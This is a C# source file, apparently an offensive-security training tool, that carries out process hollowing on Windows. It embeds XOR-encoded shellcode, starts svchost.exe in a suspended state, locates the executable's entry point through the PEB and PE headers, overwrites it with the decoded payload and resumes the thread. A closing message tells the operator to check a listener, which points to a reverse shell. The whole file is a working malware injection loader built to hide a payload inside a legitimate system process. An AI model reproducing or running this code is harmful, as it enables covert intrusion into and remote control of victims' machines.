using System;
using System.Runtime.InteropServices;

namespace ProcessHollowing
{
    public class Program
    {
        public const uint CREATE_SUSPENDED = 0x4;
        public const int PROCESSBASICINFORMATION = 0;

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
        public struct ProcessInfo
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public Int32 ProcessId;
            public Int32 ThreadId;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
        public struct StartupInfo
        {
            public uint cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public uint dwX;
            public uint dwY;
            public uint dwXSize;
            public uint dwYSize;
            public uint dwXCountChars;
            public uint dwYCountChars;
            public uint dwFillAttribute;
            public uint dwFlags;
            public short wShowWindow;
            public short cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        internal struct ProcessBasicInfo
        {
            public IntPtr Reserved1;
            public IntPtr PebAddress;
            public IntPtr Reserved2;
            public IntPtr Reserved3;
            public IntPtr UniquePid;
            public IntPtr MoreReserved;
        }

        [DllImport("kernel32.dll")]
        static extern void Sleep(uint dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        static extern bool CreateProcess(string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory,
            [In] ref StartupInfo lpStartupInfo, out ProcessInfo lpProcessInformation);

        [DllImport("ntdll.dll", CallingConvention = CallingConvention.StdCall)]
        private static extern int ZwQueryInformationProcess(IntPtr hProcess, int procInformationClass,
            ref ProcessBasicInfo procInformation, uint ProcInfoLen, ref uint retlen);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer,
            int dwSize, out IntPtr lpNumberOfbytesRW);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern uint ResumeThread(IntPtr hThread);

        public static void Main(string[] args)
        {
            // Shellcode
            byte[] buf = new byte[510] { 0x1f, 0xab, 0x60, 0x07, 0x13, 0x0b, 0x2f, 0xe3, 0xe3, 0xe3, 0xa2, 0xb2, 0xa2, 0xb3, 0xb1, 0xab, 0xd2, 0x31, 0xb2, 0xb5, 0x86, 0xab, 0x68, 0xb1, 0x83, 0xab, 0x68, 0xb1, 0xfb, 0xab, 0x68, 0xb1, 0xc3, 0xab, 0x68, 0x91, 0xb3, 0xae, 0xd2, 0x2a, 0xab, 0xec, 0x54, 0xa9, 0xa9, 0xab, 0xd2, 0x23, 0x4f, 0xdf, 0x82, 0x9f, 0xe1, 0xcf, 0xc3, 0xa2, 0x22, 0x2a, 0xee, 0xa2, 0xe2, 0x22, 0x01, 0x0e, 0xb1, 0xab, 0x68, 0xb1, 0xc3, 0xa2, 0xb2, 0x68, 0xa1, 0xdf, 0xab, 0xe2, 0x33, 0x85, 0x62, 0x9b, 0xfb, 0xe8, 0xe1, 0xec, 0x66, 0x91, 0xe3, 0xe3, 0xe3, 0x68, 0x63, 0x6b, 0xe3, 0xe3, 0xe3, 0xab, 0x66, 0x23, 0x97, 0x84, 0xab, 0xe2, 0x33, 0x68, 0xab, 0xfb, 0xa7, 0x68, 0xa3, 0xc3, 0xb3, 0xaa, 0xe2, 0x33, 0x00, 0xb5, 0xab, 0x1c, 0x2a, 0xa2, 0x68, 0xd7, 0x6b, 0xae, 0xd2, 0x2a, 0xab, 0xe2, 0x35, 0xab, 0xd2, 0x23, 0xa2, 0x22, 0x2a, 0xee, 0x4f, 0xa2, 0xe2, 0x22, 0xdb, 0x03, 0x96, 0x12, 0xaf, 0xe0, 0xaf, 0xc7, 0xeb, 0xa6, 0xda, 0x32, 0x96, 0x3b, 0xbb, 0xa7, 0x68, 0xa3, 0xc7, 0xaa, 0xe2, 0x33, 0x85, 0xa2, 0x68, 0xef, 0xab, 0xa7, 0x68, 0xa3, 0xff, 0xaa, 0xe2, 0x33, 0xa2, 0x68, 0xe7, 0x6b, 0xa2, 0xbb, 0xab, 0xe2, 0x33, 0xa2, 0xbb, 0xbd, 0xba, 0xb9, 0xa2, 0xbb, 0xa2, 0xba, 0xa2, 0xb9, 0xab, 0x60, 0x0f, 0xc3, 0xa2, 0xb1, 0x1c, 0x03, 0xbb, 0xa2, 0xba, 0xb9, 0xab, 0x68, 0xf1, 0x0a, 0xa8, 0x1c, 0x1c, 0x1c, 0xbe, 0xaa, 0x5d, 0x94, 0x90, 0xd1, 0xbc, 0xd0, 0xd1, 0xe3, 0xe3, 0xa2, 0xb5, 0xaa, 0x6a, 0x05, 0xab, 0x62, 0x0f, 0x43, 0xe2, 0xe3, 0xe3, 0xaa, 0x6a, 0x06, 0xaa, 0x5f, 0xe1, 0xe3, 0xe3, 0xd6, 0x23, 0x4b, 0xce, 0x25, 0xa2, 0xb7, 0xaa, 0x6a, 0x07, 0xaf, 0x6a, 0x12, 0xa2, 0x59, 0xaf, 0x94, 0xc5, 0xe4, 0x1c, 0x36, 0xaf, 0x6a, 0x09, 0x8b, 0xe2, 0xe2, 0xe3, 0xe3, 0xba, 0xa2, 0x59, 0xca, 0x63, 0x88, 0xe3, 0x1c, 0x36, 0x89, 0xe9, 0xa2, 0xbd, 0xb3, 0xb3, 0xae, 0xd2, 0x2a, 0xae, 0xd2, 0x23, 0xab, 0x1c, 0x23, 0xab, 0x6a, 0x21, 0xab, 0x1c, 0x23, 0xab, 0x6a, 0x22, 0xa2, 0x59, 0x09, 0xec, 0x3c, 0x03, 0x1c, 0x36, 0xab, 0x6a, 0x24, 0x89, 0xf3, 0xa2, 0xbb, 0xaf, 0x6a, 0x01, 0xab, 0x6a, 0x1a, 0xa2, 0x59, 0x7a, 0x46, 0x97, 0x82, 0x1c, 0x36, 0x66, 0x23, 0x97, 0xe9, 0xaa, 0x1c, 0x2d, 0x96, 0x06, 0x0b, 0x70, 0xe3, 0xe3, 0xe3, 0xab, 0x60, 0x0f, 0xf3, 0xab, 0x6a, 0x01, 0xae, 0xd2, 0x2a, 0x89, 0xe7, 0xa2, 0xbb, 0xab, 0x6a, 0x1a, 0xa2, 0x59, 0xe1, 0x3a, 0x2b, 0xbc, 0x1c, 0x36, 0x60, 0x1b, 0xe3, 0x9d, 0xb6, 0xab, 0x60, 0x27, 0xc3, 0xbd, 0x6a, 0x15, 0x89, 0xa3, 0xa2, 0xba, 0x8b, 0xe3, 0xf3, 0xe3, 0xe3, 0xa2, 0xbb, 0xab, 0x6a, 0x11, 0xab, 0xd2, 0x2a, 0xa2, 0x59, 0xbb, 0x47, 0xb0, 0x06, 0x1c, 0x36, 0xab, 0x6a, 0x20, 0xaa, 0x6a, 0x24, 0xae, 0xd2, 0x2a, 0xaa, 0x6a, 0x13, 0xab, 0x6a, 0x39, 0xab, 0x6a, 0x1a, 0xa2, 0x59, 0xe1, 0x3a, 0x2b, 0xbc, 0x1c, 0x36, 0x60, 0x1b, 0xe3, 0x9e, 0xcb, 0xbb, 0xa2, 0xb4, 0xba, 0x8b, 0xe3, 0xa3, 0xe3, 0xe3, 0xa2, 0xbb, 0x89, 0xe3, 0xb9, 0xa2, 0x59, 0xe8, 0xcc, 0xec, 0xd3, 0x1c, 0x36, 0xb4, 0xba, 0xa2, 0x59, 0x96, 0x8d, 0xae, 0x82, 0x1c, 0x36, 0xaa, 0x1c, 0x2d, 0x0a, 0xdf, 0x1c, 0x1c, 0x1c, 0xab, 0xe2, 0x20, 0xab, 0xca, 0x25, 0xab, 0x66, 0x15, 0x96, 0x57, 0xa2, 0x1c, 0x04, 0xbb, 0x89, 0xe3, 0xba, 0xaa, 0x24, 0x21, 0x13, 0x56, 0x41, 0xb5, 0x1c, 0x36 };
            // End Shellcode


            // Decoding 
            // XOR decoding
            for (int i = 0; i < buf.Length; i++)
            {
                buf[i] = (byte)(buf[i] ^ 0xe3);
            }
            // End Decoding


            // Start 'svchost.exe' in a suspended state
            StartupInfo sInfo = new StartupInfo();
            ProcessInfo pInfo = new ProcessInfo();
            bool cResult = CreateProcess(null, "c:\\windows\\system32\\svchost.exe", IntPtr.Zero, IntPtr.Zero,
                false, CREATE_SUSPENDED, IntPtr.Zero, null, ref sInfo, out pInfo);
            Console.WriteLine($"Started 'svchost.exe' in a suspended state with PID {pInfo.ProcessId}. Success: {cResult}.");

            // Get Process Environment Block (PEB) memory address of suspended process (offset 0x10 from base image)
            ProcessBasicInfo pbInfo = new ProcessBasicInfo();
            uint retLen = new uint();
            long qResult = ZwQueryInformationProcess(pInfo.hProcess, PROCESSBASICINFORMATION, ref pbInfo, (uint)(IntPtr.Size * 6), ref retLen);
            IntPtr baseImageAddr = (IntPtr)((Int64)pbInfo.PebAddress + 0x10);
            Console.WriteLine($"Got process information and located PEB address of process at {"0x" + baseImageAddr.ToString("x")}. Success: {qResult == 0}.");

            // Get entry point of the actual process executable
            // This one is a bit complicated, because this address differs for each process (due to Address Space Layout Randomization (ASLR))
            // From the PEB (address we got in last call), we have to do the following:
            // 1. Read executable address from first 8 bytes (Int64, offset 0) of PEB and read data chunk for further processing
            // 2. Read the field 'e_lfanew', 4 bytes at offset 0x3C from executable address to get the offset for the PE header
            // 3. Take the memory at this PE header add an offset of 0x28 to get the Entrypoint Relative Virtual Address (RVA) offset
            // 4. Read the value at the RVA offset address to get the offset of the executable entrypoint from the executable address
            // 5. Get the absolute address of the entrypoint by adding this value to the base executable address. Success!

            // 1. Read executable address from first 8 bytes (Int64, offset 0) of PEB and read data chunk for further processing
            byte[] procAddr = new byte[0x8];
            byte[] dataBuf = new byte[0x200];
            IntPtr bytesRW = new IntPtr();
            bool result = ReadProcessMemory(pInfo.hProcess, baseImageAddr, procAddr, procAddr.Length, out bytesRW);
            IntPtr executableAddress = (IntPtr)BitConverter.ToInt64(procAddr, 0);
            result = ReadProcessMemory(pInfo.hProcess, executableAddress, dataBuf, dataBuf.Length, out bytesRW);
            Console.WriteLine($"DEBUG: Executable base address: {"0x" + executableAddress.ToString("x")}.");

            // 2. Read the field 'e_lfanew', 4 bytes (UInt32) at offset 0x3C from executable address to get the offset for the PE header
            uint e_lfanew = BitConverter.ToUInt32(dataBuf, 0x3c);
            Console.WriteLine($"DEBUG: e_lfanew offset: {"0x" + e_lfanew.ToString("x")}.");

            // 3. Take the memory at this PE header add an offset of 0x28 to get the Entrypoint Relative Virtual Address (RVA) offset
            uint rvaOffset = e_lfanew + 0x28;
            Console.WriteLine($"DEBUG: RVA offset: {"0x" + rvaOffset.ToString("x")}.");

            // 4. Read the 4 bytes (UInt32) at the RVA offset to get the offset of the executable entrypoint from the executable address
            uint rva = BitConverter.ToUInt32(dataBuf, (int)rvaOffset);
            Console.WriteLine($"DEBUG: RVA value: {"0x" + rva.ToString("x")}.");

            // 5. Get the absolute address of the entrypoint by adding this value to the base executable address. Success!
            IntPtr entrypointAddr = (IntPtr)((Int64)executableAddress + rva);
            Console.WriteLine($"Got executable entrypoint address: {"0x" + entrypointAddr.ToString("x")}.");

            // Overwrite the memory at the identified address to 'hijack' the entrypoint of the executable
            result = WriteProcessMemory(pInfo.hProcess, entrypointAddr, buf, buf.Length, out bytesRW);
            Console.WriteLine($"Overwrote entrypoint with payload. Success: {result}.");

            // Resume the thread to trigger our payload
            uint rResult = ResumeThread(pInfo.hThread);
            Console.WriteLine($"Triggered payload. Success: {rResult == 1}. Check your listener!");
        }
    }
}
